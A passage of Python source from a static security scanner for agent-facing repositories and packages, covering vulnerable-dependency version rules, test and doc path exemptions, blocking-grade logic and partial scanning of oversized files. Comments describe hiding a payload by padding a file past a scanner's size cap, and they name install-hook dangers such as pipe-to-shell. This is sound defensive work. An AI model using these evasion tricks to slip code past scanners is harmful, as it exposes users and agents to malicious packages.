    return bool(DANGEROUS_DELETE_ROOT_RE.search(first))
_SAFE_OPEN_PATTERNS = [
    # Path(...).open() or Path(...).read_text() / write_text()
    re.compile(r"Path\s*\(.*\)\s*\.(?:open|read_text|write_text|read_bytes|write_bytes)\s*\("),
    # open() with a hardcoded string path (no variable interpolation)
    re.compile(r"""open\s*\(\s*['"][^'"{}$]+['"]\s*[,)]"""),
    # with open(..., hardcoded path) as f — context manager with string literal path
    re.compile(r"""with\s+open\s*\(\s*['"][^'"{}$]+['"]"""),
]

# Config file extensions — reading these is almost always legitimate
_CONFIG_FILE_EXTENSIONS = frozenset({
    ".json", ".yml", ".yaml", ".toml", ".cfg", ".ini", ".conf",
    ".xml", ".properties", ".env.example", ".env.template",
})

# Safe write destinations — writing to these directories is expected behavior
_SAFE_WRITE_DIRS = frozenset({
    "logs", "log", "tmp", "temp", ".cache", "cache", "__pycache__",
    ".tmp", "output", "out", "build", "dist", ".build",
})

# Regex: open() reading a config file by extension
_CONFIG_FILE_READ_RE = re.compile(
    r"""open\s*\([^)]*['"][\w./\\-]+\.(?:json|ya?ml|toml|cfg|ini|conf|xml|properties)['"]""",
)

# Regex: writing to a known safe directory (logs/, tmp/, .cache/, etc.)
_SAFE_WRITE_DIR_RE = re.compile(
    r"""open\s*\([^)]*['"](/?(?:[\w.-]+/)*(?:logs?|tmp|temp|\.cache|cache|output|out|build|dist)/[^'"]+)['"]""",
)

# Regex: safe exec/eval — e.g. ast.literal_eval, json.loads with exec in name
_SAFE_EVAL_RE = re.compile(
    r"""(?:ast\.literal_eval|json\.loads?|yaml\.safe_load)\s*\(""",
)

# Regex: safe DB execute — db.execute(), session.execute(), conn.execute(), etc.
_SAFE_DB_EXEC_RE = re.compile(
    r"""(?:await\s+)?(?:\w+\.)?(?:db|session|conn(?:ection)?|cursor|engine|tx|transaction)\.exec(?:ute|utescalar|utemany)\s*\(""",
    re.IGNORECASE,
)

# ---------------------------------------------------------------------------
# Known vulnerable dependency patterns (major CVEs / critical issues)
# Each: (package_name_pattern, vulnerable_version_pattern, severity, description)
# ---------------------------------------------------------------------------
# Version-operator shorthand for the vuln rules. Matches only CEILING/EXACT
# constraints (`==` `=` `<` `<=` `~=`) that actually pin a package INTO a vulnerable
# range — never a FLOOR (`>=` `>`), which permits a patched higher version and so is
# not, by itself, evidence of a vulnerable install. (`pyyaml>=5.3.1` allows safe 6.x —
# it was wrongly flagged as the `<6.0` critical on typer/fastapi.)
_VER = r"\s*(?:==|<=?|~=|=)\s*['\"]?"
# The package name starts a requirement, never the tail of another name:
# ``types-requests==2.31.0.1`` / ``types-PyYAML==5.4`` / ``pytest-flask==1.3`` are
# other packages (stubs and plugins), not a pin of requests / PyYAML / Flask.
_PKG = r"(?<![\w.-])"
# The same operators, with the operator and the version captured for a rule that
# compares versions (``_VULN_FIXED_IN``) instead of matching a version prefix.
_VER_CAPTURE = (r"\s*(?P<op>==|<=?|~=|=)\s*['\"]?"
                r"(?P<ver>\d+(?:\.\d+)*(?:\.\*|\.?[A-Za-z][\w.]*)?)")

_VULN_DEPS: list[tuple[str, re.Pattern[str], str, str]] = [
    # -- Python packages --
    (
        "requests",
        # Compared as a version (``_VULN_FIXED_IN``): the old ``2\.\d{1,2}`` prefix
        # matched every pinned 2.x, fixed releases included (``requests==2.33.0``).
        re.compile(_PKG + r"requests" + _VER_CAPTURE),
        "high",
        "requests <2.31.0 leaks Proxy-Authorization header",
    ),
    (
        "urllib3",
        re.compile(_PKG + r"urllib3" + _VER + r"1\.2[0-5]\b"),
        "high",
        "urllib3 <1.26.18 cookie/header leak",
    ),
    (
        "cryptography",
        re.compile(
            _PKG + r"cryptography" + _VER
            + r"(3\d*\.|[012]\.|40\.|41\.0\.[012]\b)",
        ),
        "critical",
        "cryptography <41.0.3 OpenSSL vulnerabilities",
    ),
    (
        "pyjwt",
        re.compile(_PKG + r"[Pp]y[Jj][Ww][Tt]" + _VER + r"[01]\."),
        "high",
        "PyJWT <2.0 algorithm confusion vulnerability",
    ),
    (
        "django",
        re.compile(_PKG + r"[Dd]jango" + _VER + r"[0-3]\."),
        "critical",
        "Django <4.0 EOL with unpatched CVEs",
    ),
    (
        "flask",
        re.compile(_PKG + r"[Ff]lask" + _VER + r"[01]\."),
        "high",
        "Flask <2.0 missing security fixes",
    ),
    (
        "pillow",
        re.compile(
            _PKG + r"[Pp]illow" + _VER + r"(9\.[0-4]\.|[0-8]\.)",
        ),
        "high",
        "Pillow <9.5.0 buffer overflow CVEs",
    ),
    (
        "setuptools",
        re.compile(
            _PKG + r"setuptools" + _VER + r"(6[0-4]\.|[0-5]\d?\.)",
        ),
        "medium",
        "setuptools <65.5.1 CVE-2022-40897 ReDoS",
    ),
    (
        "certifi",
        re.compile(_PKG + r"certifi" + _VER + r"202[0-2]\."),
        "high",
        "certifi <2023.07.22 revoked e-Tugra root cert",
    ),
    (
        "aiohttp",
        re.compile(_PKG + r"aiohttp" + _VER + r"3\.[0-8]\."),
        "high",
        "aiohttp <3.9.0 HTTP request smuggling CVEs",
    ),
    (
        "jinja2",
        re.compile(_PKG + r"[Jj]inja2" + _VER + r"[0-2]\."),
        "high",
        "Jinja2 <3.0 sandbox escape vulnerabilities",
    ),
    (
        "sqlalchemy",
        re.compile(
            _PKG + r"[Ss][Qq][Ll][Aa]lchemy" + _VER + r"1\.[0-3]\.",
        ),
        "medium",
        "SQLAlchemy <1.4 SQL injection edge cases",
    ),
    (
        "lxml",
        re.compile(_PKG + r"lxml" + _VER + r"4\.[0-8]\."),
        "high",
        "lxml <4.9.1 CVE-2022-2309",
    ),
    (
        "paramiko",
        re.compile(_PKG + r"paramiko" + _VER + r"[0-2]\."),
        "high",
        "paramiko <3.0 auth bypass / RCE vulnerabilities",
    ),
    (
        "pyyaml",
        re.compile(
            _PKG + r"[Pp][Yy][Yy][Aa][Mm][Ll]" + _VER + r"[0-5]\.",
        ),
        "critical",
        "PyYAML <6.0 unsafe YAML deserialization",
    ),
    # -- Node.js packages --
    (
        "jsonwebtoken",
        re.compile(r'"jsonwebtoken"\s*:\s*"[\^~]?[0-7]\.'),
        "high",
        "jsonwebtoken <8.5.1 algorithm confusion",
    ),
    (
        "lodash",
        re.compile(r'"lodash"\s*:\s*"[\^~]?[0-3]\.'),
        "high",
        "lodash <4.17.21 prototype pollution",
    ),
    (
        "express",
        re.compile(r'"express"\s*:\s*"[\^~]?[0-3]\.'),
        "medium",
        "express <4.x EOL, missing security patches",
    ),
    (
        "axios",
        re.compile(r'"axios"\s*:\s*"[\^~]?0\.'),
        "medium",
        "axios 0.x SSRF and ReDoS vulnerabilities",
    ),
    (
        "node-fetch",
        re.compile(r'"node-fetch"\s*:\s*"[\^~]?[01]\.'),
        "medium",
        "node-fetch <2.6.7 CVE-2022-0235",
    ),
    (
        "minimist",
        re.compile(r'"minimist"\s*:\s*"[\^~]?[01]\.[0-1]\.'),
        "high",
        "minimist <1.2.6 prototype pollution",
    ),
    (
        "tar",
        re.compile(r'"tar"\s*:\s*"[\^~]?[0-5]\.'),
        "high",
        "tar <6.1.9 arbitrary file creation",
    ),
    (
        "got",
        re.compile(r'"got"\s*:\s*"[\^~]?[0-9]\.'),
        "medium",
        "got <11.8.5 open redirect vulnerability",
    ),
    (
        "shell-quote",
        re.compile(r'"shell-quote"\s*:\s*"[\^~]?1\.[0-6]\.'),
        "critical",
        "shell-quote <1.7.3 command injection",
    ),
    (
        "passport",
        re.compile(r'"passport"\s*:\s*"[\^~]?0\.[0-5]\.'),
        "high",
        "passport <0.6.0 session fixation",
    ),
]

# Rules matched by ``_VER_CAPTURE`` and decided by comparing versions: the first fixed
# release. The rule fires only when the constraint allows NOTHING at or above it.
_VULN_FIXED_IN: dict[str, tuple[int, ...]] = {
    "requests": (2, 31, 0),
}


def _version_key(ver: str) -> tuple[int, ...]:
    """``2.31.0`` -> (2, 31, 0). A pre-release / dev segment (``2.31.0rc1``) sorts just
    below its release: (2, 31, 0, -1)."""
    out: list[int] = []
    for seg in ver.split("."):
        m = re.match(r"\d+", seg)
        if not m:
            # A separate pre-release / dev segment (``2.31.dev0``, ``2.31.0.rc1``) sorts
            # below the release; ``post`` sorts after it.
            if seg and not seg.lower().startswith("post"):
                out.append(-1)
            break
        out.append(int(m.group(0)))
        if m.end() < len(seg):
            out.append(-1)
            break
    return tuple(out)


def _version_cmp(a: tuple[int, ...], b: tuple[int, ...]) -> int:
    n = max(len(a), len(b))
    a2, b2 = a + (0,) * (n - len(a)), b + (0,) * (n - len(b))
    return (a2 > b2) - (a2 < b2)


def _pin_only_below(op: str, ver: str, fixed: tuple[int, ...]) -> bool:
    """Does the constraint ``<op><ver>`` allow only versions below ``fixed``?

    ``==`` / ``=``: the version itself (``==2.30.*``: every 2.30 release);
    ``<``: everything below ``ver``; ``<=``: up to ``ver``; ``~=``: ``ver`` up to the
    next release of its prefix (``~=2.28.0`` is 2.28.x, ``~=2.28`` is any 2.x >= 2.28).
    """
    if ver.endswith(".*"):
        if op not in ("==", "="):
            return False
        prefix = _version_key(ver[:-2])
        return bool(prefix) and -1 not in prefix and prefix < fixed[:len(prefix)]
    key = _version_key(ver)
    if not key:
        return False
    if op in ("==", "=", "<="):
        return _version_cmp(key, fixed) < 0
    if op == "<":
        return _version_cmp(key, fixed) <= 0
    if op == "~=":
        if len(key) < 2 or -1 in key:
            return False
        upper = key[:-2] + (key[-2] + 1,)
        return _version_cmp(upper, fixed) <= 0
    return False


# Dependency file names we parse
_DEP_FILES = frozenset({
    "requirements.txt", "pyproject.toml", "setup.py", "setup.cfg",
    "Pipfile", "package.json", "Cargo.toml", "Gemfile",
})


def _is_test_or_doc_file(file_path: str) -> bool:
    """Check if a file is a test, doc, or example file (lower severity)."""
    lower = file_path.lower()
    parts = Path(file_path).parts
    # Test directories and files
    if any(p in ("tests", "test", "spec", "__tests__", "testing") for p in parts):
        return True
    name = Path(file_path).stem.lower()
    if name.startswith(("test_", "test-")) or name.endswith("_test") or name.endswith("_spec"):
        return True
    if name == "conftest":
        return True
    # Co-located test/spec files that sit NEXT TO source (not under a tests/ dir):
    # foo.test.ts, foo.spec.js, Bar.test.tsx, foo_test.go's dotless form is handled
    # above. The stem check misses these because Path.stem keeps the ".test" infix.
    fname = Path(file_path).name.lower()
    if ".test." in fname or ".spec." in fname:
        return True
    # Doc / example / tutorial directories (docs_src, tutorials, cookbook, snippets…)
    if any(p in ("docs", "doc", "docs_src", "examples", "example", "samples", "sample",
                 "tutorial", "tutorials", "cookbook", "snippet", "snippets",
                 "guide", "guides", "recipes") for p in parts):
        return True
    # Tutorial/example files by name (tutorial001.py, example_client.ts, demo_app.py)
    if name.startswith(("tutorial", "example", "demo", "sample")):
        return True
    # Config examples
    if ".example" in lower or ".sample" in lower or ".template" in lower:
        return True
    return False


def _finding_is_blocking(f: object) -> bool:
    """Whether a finding should drive the HEADLINE grade/tier/number (not just the
    letter). True when it's in shipped/runtime code, OR known-malicious wherever it
    sits (a MAL finding is dangerous even under tests/). A finding with no known path
    is treated as blocking (conservative — an unlocated critical isn't waved through).
    Keeps the score, tier, grade, and headline count in agreement about one critical.
    """
    name = (getattr(f, "name", "") or "")
    if name.startswith("Known-malicious") or "malicious" in name.lower():
        return True
    # A capability (what the tool does, reported for visibility) never blocks, and
    # neither does a finding in a file the consumer never installs (sdist-only
    # Makefile / scripts/ / bench/, anything absent from the wheel).
    if not _is_defect(f) or not getattr(f, "installed", True):
        return False
    # An install hook is the package's OWN code running at install time (npm
    # lifecycle script, setup.py) — a critical/high there (fetch, pipe-to-shell,
    # eval, node -e) is the supply-chain entry point and must floor the score, even
    # though its deduction is still the bounded dependency penalty.
    if getattr(f, "category", "") == "install_hook":
        return getattr(f, "severity", "") in ("critical", "high")
    # Dependency/supply-chain vulns do NOT hard-block: a CVE in a dependency (often
    # transitive, unreachable, or severity-inflated) shouldn't floor a reputable tool to
    # the Minimal tier the way a first-party code RCE does. They flow through the separate,
    # bounded, reachability-weighted _dependency_penalty (and a known-malicious dep still
    # short-circuits above / via _DEP_MAL_PENALTY). Only FIRST-PARTY shipped code blocks.
    if getattr(f, "category", "") in _DEP_CATEGORIES:
        return False
    # A payload-shaped defect blocks wherever it sits in the artifact (see Finding.payload).
    # Blocking uses a TIGHTER exemption than the finding-weight discount: a real
    # critical in a runtime-plausible dir an author could rename into (scripts/,
    # tooling/, sandbox/, playground/, site/, a `demo_server.py` at root) still
    # floors the score. Only genuinely-non-runtime code (tests/fixtures/docs/
    # examples/benchmarks, co-located test files) is exempt from the floor — that
    # noise is still weight-discounted elsewhere, it just can't hide a real critical.
    # The location rule IS the public ``shipped`` tag (one definition, so the page and
    # the answer agree).
    return finding_is_shipped(f)


# Dirs that are truly never the runtime surface an agent connects to. STRICTER than
# _NON_PROD_DIR_MARKERS: it drops scripts/tooling/release/site/website/playground/
# sandbox/demo(s) — an author can ship the real entry point there, so a critical in
# them must still block. Used ONLY for the blocking/floor decision.
_BLOCKING_EXEMPT_DIRS = frozenset({
    "example", "examples", "sample", "samples",
    "test", "tests", "__tests__", "e2e", "integration", "fixture", "fixtures", "spec",
    "benchmark", "benchmarks", "bench", "benches", "docs", "doc",
})


def _is_blocking_exempt_path(path: str) -> bool:
    """True if a finding here should NOT drive the critical/high floor — only true
    non-runtime code (test/fixture/docs/example dirs, or a co-located test/spec file).
    Deliberately does NOT honor the demo/sample/example FILENAME-prefix or scripts/
    tooling/sandbox dirs, which are author-controlled floor-dodges."""
    parts = [p.lower() for p in Path(path).parts[:-1]]
    if any(p in _BLOCKING_EXEMPT_DIRS for p in parts):
        return True
    fname = Path(path).name.lower()
    stem = Path(path).stem.lower()
    if ".test." in fname or ".spec." in fname:
        return True
    if stem.startswith(("test_", "test-")) or stem.endswith(("_test", "_spec")) \
            or stem == "conftest":
        return True
    return False


def _regrade_misnamed_tests(findings: list[Finding], texts: dict[str, str],
                            allowlist: set[tuple[str, str]] | None,
                            paths: list[str] | None = None) -> list[Finding]:
    """Repository / local-tree scans: a file exempt for being a test (``test_*.py``,
    ``*_test.py``, under ``tests/``) keeps the exemption only when it is test code
    that nothing running imports or executes (``src.scanner.test_files``). Any other
    such file is scanned again without the test downgrade and its defects are graded
    as shipped code (``Finding.payload``: they block wherever the file sits).
    Returns the new findings list."""
    from src.scanner.test_files import not_really_tests

    partial: dict[str, set[str]] = {}
    bad = not_really_tests(texts, runs_for_consumer=lambda q: not (
        _is_blocking_exempt_path(q) or _is_infra_file(q)), paths=paths, partial=partial)
    if not bad:
        return findings
    out = [f for f in findings if f.file_path not in bad]
    for path in sorted(bad):
        fresh, _p, _s = _scan_content(texts[path], path, allowlist, not_test=True)
        for f in fresh:
            if f.kind == "defect":
                f.payload = True
        old = [f for f in findings if f.file_path == path]
        out.extend(split_by_reach(fresh, old, texts[path], partial.get(path), path))
    return out


def split_by_reach(fresh: list[Finding], old: list[Finding], text: str,
                   names: set[str] | None, path: str = "") -> list[Finding]:
    """A test file that runtime code reaches only through some of its names: findings
    in the definitions those names never reach keep the test grading (``old``), the
    rest are graded as shipped (``fresh``). ``names`` None: the whole module."""
    if names is None:
        return fresh
    from src.scanner.test_files import unreached_lines
    gone = unreached_lines(text, names, path)
    if not gone:
        return fresh
    return ([f for f in fresh if f.line_number not in gone]
            + [f for f in old if f.line_number in gone])


def _blocking_crit_count(result: object) -> int:
    """Blocking-critical count, tolerant of lightweight fakes (fall back to raw)."""
    v = getattr(result, "shipped_critical_count", None)
    return getattr(result, "critical_count", 0) if v is None else v


def _blocking_high_count(result: object) -> int:
    v = getattr(result, "shipped_high_count", None)
    return getattr(result, "high_count", 0) if v is None else v


def _owner_excluded(path: str, excl: set[str]) -> bool:
    """Whether the repo's own scan config (``.agentgraph-scan.yml`` ``exclude``, lower
    case) leaves ``path`` out: a case-insensitive substring match."""
    low = path.lower()
    return any(e in low for e in excl)


def _is_scannable_item(it: dict, excl: set[str]) -> bool:
    """Whether a tree item is in the repo scan's selectable set (before the file cap)."""
    path = it["path"]
    return (not _should_skip_path(path)
            and it.get("size", 0) <= _MAX_FILE_SIZE
            and (_is_source_file(path) or _is_git_config_file(path)
                 or _is_git_hook_file(path) or _hook_script_path(path)
                 or _hook_named_file(path))
            and not _owner_excluded(path, excl))


def _select_scan_files(
    tree: list[dict], user_excludes: set[str] | None = None,
) -> tuple[list[dict], int, bool]:
    """Filter a file tree to the scannable set, cap at ``_MAX_FILES_PER_REPO``, and
    order a big monorepo so the sample favors shipped source over test/vendored files.

    Returns ``(scan_files, total_scannable, sampled)``. Shared by ``scan_repo``
    (hosted, GitHub tree) and ``local_scan.scan_local`` (offline, git-tracked tree)
    so the two paths select the SAME files — file selection can't drift between them.
    """
    excl = {e.lower() for e in (user_excludes or set())}
    scannable = [it for it in tree if _is_scannable_item(it, excl)]
    total = len(scannable)
    sampled = total > _MAX_FILES_PER_REPO
    if total > _MAX_FILES_PER_REPO:
        # Grade the shipped surface first, not the test/example/vendored tree, so a
        # 200-file sample of a monorepo is representative of what an agent runs.
        scannable.sort(key=lambda it: (
            _is_nonshipped_path(it["path"]) or _is_test_or_doc_file(it["path"]),
            it["path"].count("/"),
            it["path"],
        ))
    return scannable[:_MAX_FILES_PER_REPO], total, sampled


# Source files over ``_MAX_FILE_SIZE`` are not skipped silently: padding a file past a
# scanner's size cap with filler, then putting the payload at the end, is a published
# evasion (Pluto Security, "Malicious MCP servers, clean scans", 2026-09-15: 16.2 MiB of
# weather text before the payload). The first and last ``_OVERSIZED_WINDOW`` bytes are
# scanned and the file is disclosed as only partly read.
_OVERSIZED_WINDOW = 256_000
_MAX_OVERSIZED_FILES = 10
# Closers of a multi-line string or comment. A tail window that begins inside the
# filler docstring sees the closing quote as an OPENING one and would treat the code
# after it as prose, so the text after the last closer is scanned on its own too.
_TAIL_CLOSERS = ('"""', "'''", "*/")


def _oversized_scan_files(
    tree: list[dict], user_excludes: set[str] | None = None, *, limit: int | None = None,
) -> list[dict]:
    """Source files in ``tree`` over ``_MAX_FILE_SIZE`` that ``_select_scan_files``
    leaves out, shipped paths first, at most ``limit`` (default ``_MAX_OVERSIZED_FILES``;
    ``0`` = all, for counting the coverage gap)."""
    excl = {e.lower() for e in (user_excludes or set())}
    big = [
        it for it in tree
        if it.get("size", 0) > _MAX_FILE_SIZE
        and not _should_skip_path(it["path"])
        and _is_oversized_code_file(it["path"])
        and not any(e in it["path"].lower() for e in excl)
    ]
    big.sort(key=lambda it: (
        _is_nonshipped_path(it["path"]) or _is_test_or_doc_file(it["path"]), it["path"],
    ))
    if limit == 0:
        return big
    return big[:_MAX_OVERSIZED_FILES if limit is None else limit]


def _is_oversized_code_file(path: str) -> bool:
    """Code an interpreter runs (``_PAYLOAD_CODE_EXTS``). Oversized data files (a 1.2 MB
    endpoints.json, a type table) can't hide a call, so they stay out of this pass."""
    return Path(path).suffix.lower() in _PAYLOAD_CODE_EXTS and _is_source_file(path)


# Text files in an agent-instruction directory (``skills/x/reference.md``) that an agent
# may be handed to read; data and code there are counted by the other rules.
_AGENT_TEXT_EXTS = (".md", ".mdc", ".markdown", ".txt")
# Files whose NAME makes them agent instructions or tool definitions, wherever they sit.
# Over the read cap they are not read at all, and they are exactly what the scanner
# exists to read: the only oversized files that are a decision input (Review).
AGENT_INSTRUCTION_FILE_NAMES = frozenset({
    "skill.md", "agents.md", "claude.md", "mcp.json", ".mcp.json", "server.json",
    "tools.json",
})


def is_oversized_agent_file(path: str) -> bool:
    """A file NAMED as agent instructions or tool definitions (SKILL.md, AGENTS.md,
    CLAUDE.md, mcp.json, server.json, tools.json) anywhere in the tree. Over the read
    cap it is counted in ``oversized_agent_files``, which reads Review. A file a SKILL.md
    links is handled by the skill scan (``skill_refs_unread``)."""
    parts = [p for p in str(path).replace("\\", "/").lower().split("/") if p]
    return bool(parts) and parts[-1] in AGENT_INSTRUCTION_FILE_NAMES


def is_oversized_display_file(path: str) -> bool:
    """A non-source file whose size gap is still worth disclosing (display only, in
    ``oversized_files``): an agent-instruction text file by directory (an unreferenced
    ``skills/x/notes.md``), a ``.mdc`` rule, any other agent-instruction name, and an
    OpenAPI spec (a tool-definition surface). A README and files under ``.github/`` are
    left out."""
    from src.scanner.package_context import AGENT_INSTRUCTION_DIRS, AGENT_INSTRUCTION_NAMES
    parts = [p for p in str(path).replace("\\", "/").lower().split("/") if p]
    if not parts:
        return False
    name = parts[-1]
    if name.startswith("readme"):
        return False
    if name in AGENT_INSTRUCTION_NAMES or name.endswith(".mdc") or name.startswith("openapi."):
        return True
    dirs = [p for p in parts[:-1] if p != ".github"]
    return name.endswith(_AGENT_TEXT_EXTS) and any(p in AGENT_INSTRUCTION_DIRS for p in dirs)


def _oversized_gap_counts(
    tree: list[dict], user_excludes: set[str] | None = None,
) -> tuple[int, int]:
    """(oversized, of which agent-instruction files) for the coverage gaps: every blob
    over the read cap the scan would have read (a source file of any extension, an
    agent-instruction file, an OpenAPI spec), not only the code files whose head and
    tail are read. Only the second count (by file name) is a decision input."""
    excl = {e.lower() for e in (user_excludes or set())}
    n = agent = 0
    for it in tree:
        path = str(it.get("path") or "")
        if (not path or int(it.get("size", 0) or 0) <= _MAX_FILE_SIZE
                or _should_skip_path(path) or any(e in path.lower() for e in excl)):
            continue
        is_agent = is_oversized_agent_file(path)
        if is_agent or _is_source_file(path) or is_oversized_display_file(path):
            n += 1
            agent += int(is_agent)
    return n, agent


def _looks_padded(head: str, file_path: str) -> bool:
    """Whether the head of an oversized file is filler: one long line repeated over a
    third of the rows, or (in Python) almost all docstring / multi-line string."""
    from collections import Counter
    rows = [ln.strip() for ln in head.split("\n") if ln.strip()]
    if len(rows) < 200:
        return False
    line, n = Counter(r for r in rows if len(r) >= 30).most_common(1)[0] if any(
        len(r) >= 30 for r in rows) else ("", 0)
    if line and n / len(rows) >= 0.3:
        return True
    if Path(file_path).suffix.lower() == ".py":
        total = head.count("\n") + 1
        return len(_python_prose_lines(head)) / total >= 0.9
    return False


_TRIPLE_OPENER_RE = re.compile(r"""^([rRbBuU]{0,2})('''|\"\"\")""")


def oversized_tail(text: str, file_path: str) -> str:
    """The tail window of an oversized file whose WHOLE text is in hand (a package
    scan). A Python window cut inside a multi-line string reads the closing quotes as
    opening ones, so the string's text becomes code and the code after it becomes
    prose (huggingface_hub's 728 KB hf_api.py: `webhook.site` in `list_webhooks`
    doctest output read as 4 critical exfil URLs, 2026-12-11). The full file's
    tokenizer finds the string that straddles the window's first line, and:

    * when that string opens at most ``_OVERSIZED_WINDOW`` bytes before the window,
      the window starts on the line where it opens, so the string is read exactly as
      a full scan reads it (the window only grows: no new gap);
    * when it opens further back and is a real docstring (the first statement of a
      module, class or function body), the window is unchanged and the docstring's
      opening quotes are put back in front of it, which again reads its text as a
      full scan would;
    * anything else (any other string, an f-string, a file that does not tokenize or
      parse) keeps the plain window.

    The result is passed as ``tail`` to :func:`_scan_oversized_text`, which drops its
    first (partial) line: an aligned window is returned behind a newline."""
    import io
    import tokenize

    plain = text[-_OVERSIZED_WINDOW:]
    if Path(file_path).suffix.lower() not in (".py", ".pyw") or len(text) <= _OVERSIZED_WINDOW:
        return plain
    start = len(text) - _OVERSIZED_WINDOW
    first = text.find("\n", start) + 1  # the first whole line in the window
    if first <= 0:
        return plain
    row = text.count("\n", 0, first) + 1  # 1-based
    fstring_rows: list[int] = []
    fs_start = getattr(tokenize, "FSTRING_START", None)
    fs_end = getattr(tokenize, "FSTRING_END", None)
    straddle: tuple[int, int, str] | None = None  # (open row, close row, token text)
    try:
        for tok in tokenize.generate_tokens(io.StringIO(text).readline):
            srow, erow = tok.start[0], tok.end[0]
            if srow > row and not fstring_rows:
                break
            if fs_start is not None and tok.type == fs_start:
                fstring_rows.append(srow)
                continue
            if fs_end is not None and tok.type == fs_end and fstring_rows:
                opened = fstring_rows.pop()
                if not fstring_rows and opened < row <= erow:
                    straddle = (opened, erow, "")
                    break
                continue
            if tok.type == tokenize.STRING and srow < row <= erow:
                straddle = (srow, erow, tok.string)
                break
    except (tokenize.TokenError, SyntaxError, IndentationError, ValueError):
        return plain
    if straddle is None:
        return plain
    srow, erow, tok_text = straddle
    off = 0
    for _ in range(srow - 1):
        off = text.find("\n", off) + 1
        if off <= 0:
            return plain
    if start - off <= _OVERSIZED_WINDOW:
        return "\n" + text[off:]
    om = _TRIPLE_OPENER_RE.match(tok_text)
    if not om:
        return plain
    try:
        tree = ast.parse(text)
    except (SyntaxError, ValueError):
        return plain
    for node in ast.walk(tree):
        if not isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef,
                                 ast.AsyncFunctionDef)) or not node.body:
            continue
        d = node.body[0]
        if (isinstance(d, ast.Expr) and isinstance(d.value, ast.Constant)
                and isinstance(d.value.value, str) and d.lineno == srow
                and d.end_lineno == erow):
            return "\n" + om.group(0) + "\n" + text[first:]
    return plain


def _scan_oversized_text(
    head: str | None, tail: str | None, file_path: str, size: int,
    allowlist: set[tuple[str, str]] | None = None, *, payloads_full_severity: bool = False,
    payload_only: bool = False,
) -> list[Finding]:
    """Findings for a source file too large to scan whole: the static engine over its
    first and last ``_OVERSIZED_WINDOW`` bytes (``None`` = not readable), plus one
    disclosure finding. A tail finding's line number is unknown and reported as 0."""
    windows: list[tuple[str, bool]] = []
    if head:
        cut = head.rfind("\n")
        windows.append((head[:cut + 1] if cut > 0 else head, True))
    if tail:
        cut = tail.find("\n")
        body = tail[cut + 1:] if 0 <= cut < len(tail) - 1 else tail
        windows.append((body, False))
        last = max((body.rfind(t) + len(t) for t in _TAIL_CLOSERS if t in body), default=-1)
        if 0 < last < len(body):
            windows.append((body[last:], False))
    out: list[Finding] = []
    seen: set[tuple[str, str]] = set()
    for text, is_head in windows:
        try:
            # A window has no frontmatter and no whole-file context: the strict engine
            # grades a SKILL.md window (skill_body_prose=False).
            found, _pos, _sup = _scan_content(
                text, file_path, allowlist, payloads_full_severity=payloads_full_severity,
                skill_body_prose=False, payload_only=payload_only)
        except Exception:  # noqa: BLE001 — a window that fails to scan is just unread
            continue
        for f in found:
            key = (f.name, f.snippet)
            if key in seen:
                continue
            seen.add(key)
            if not is_head:
                f.line_number = 0
            out.append(f)
    padded = bool(head) and _looks_padded(head, file_path)
    read = ("first and last 256 KB scanned" if head and tail
            else "first 256 KB scanned" if head else "not read")
    out.append(Finding(
        category="obfuscation",
        name=("Oversized source file padded with filler" if padded
              else "Source file too large to scan in full"),
        # Padded, or not read at all: medium. Head and tail read, no filler: low.
        severity="medium" if padded or not (head or tail) else "low",
        file_path=file_path,
        line_number=0,
        snippet=f"{size:,} bytes; {read}",
        remediation=_why(
            "a source file this large is only partly scanned; padding past a scanner's "
            "size limit hides code", "obfuscation", "defect"),
    ))
    return out


async def _fetch_file_window(
    owner: str, repo: str, path: str, ref: str | None, *, tail: bool,
) -> str | None:
    """The first (``tail=False``) or last ``_OVERSIZED_WINDOW`` bytes of a repo file over
    the unmetered raw host, by HTTP Range. None without a ref or on any failure (a
    private repo 404s there); the caller then discloses the file as not read."""
    if not ref:
        return None
    rng = f"bytes=-{_OVERSIZED_WINDOW}" if tail else f"bytes=0-{_OVERSIZED_WINDOW - 1}"
    url = f"https://raw.githubusercontent.com/{owner}/{repo}/{ref}/{path}"
    try:
        async with httpx.AsyncClient(timeout=_TIMEOUT, follow_redirects=True) as client:
            resp = await client.get(url, headers={"Range": rng})
    except httpx.HTTPError:
        return None
    if resp.status_code not in (200, 206):
        return None
    data = resp.content
    if resp.status_code == 200:  # Range ignored: keep the window we asked for
        data = data[-_OVERSIZED_WINDOW:] if tail else data[:_OVERSIZED_WINDOW]
    return data.decode("utf-8", errors="replace")


# Developer/build tooling that is NEVER part of an installed package: `pip install`
# never runs a Makefile, tox.ini, noxfile.py or .pre-commit-config.yaml, and `bench/`
# / `_cffi_src/` (cffi build inputs compiled into the wheel) ship nothing. Used both
# for repo-scan downgrading (_is_infra_file) and the artifact `installed` gate.
_BUILD_TOOLING_NAMES = frozenset({
    "makefile", "gnumakefile", "tox.ini", "noxfile.py", "justfile",
    ".pre-commit-config.yaml", ".pre-commit-config.yml", "manifest.in",
})
_BUILD_TOOLING_DIRS = frozenset({"bench", "benches", "benchmark", "benchmarks", "_cffi_src"})


def _is_build_tooling_file(file_path: str) -> bool:
    """True for build/dev tooling a consumer never installs or runs (see above)."""
    lname = Path(file_path).name.lower()
    if lname in _BUILD_TOOLING_NAMES:
        return True
    parts = [p.lower() for p in Path(file_path).parts[:-1]]
    return any(p in _BUILD_TOOLING_DIRS for p in parts)


# Repo infrastructure a consumer never builds or runs: the project's own CI/release
# machines (`infra/`, `ci/`, `*-runner/` bootstrap scripts, `scripts/release*`) and the
# CI-config dirs. Limited to script/config files so an author can't park importable
# source (.py/.js/.rs …) under `infra/` to dodge the floor.
_CI_CONFIG_DIRS = frozenset({".github", ".gitlab", ".circleci", ".buildkite"})
_INFRA_DIRS = frozenset({"infra", "ci", ".ci"})
# (Not .devcontainer/: its postCreateCommand runs automatically when the repo is
# opened in a dev container, an autorun on the clone-and-open path.)
_DEV_TOP_DIRS = frozenset({"dev", "hack"})
_SCRIPT_CONFIG_EXTS = frozenset({
    ".sh", ".bash", ".zsh", ".ps1", ".bat", ".cmd",
    ".yml", ".yaml", ".tf", ".tfvars", ".hcl", ".toml", ".json", ".cfg", ".conf", ".ini",
})


_DOCS_BUILD_STEM_RE = re.compile(
    r"^(?:(?:build|deploy|gen(?:erate)?|make|publish|serve)[-_]docs?|"
    r"docs?[-_](?:build|deploy|gen(?:erate)?|publish|serve))$")


def _is_script_or_config(file_path: str) -> bool:
    return Path(file_path).suffix.lower() in _SCRIPT_CONFIG_EXTS


def _is_dev_tooling_script(file_path: str) -> bool:
    """A local-development helper script / config (vllm semantic-router's
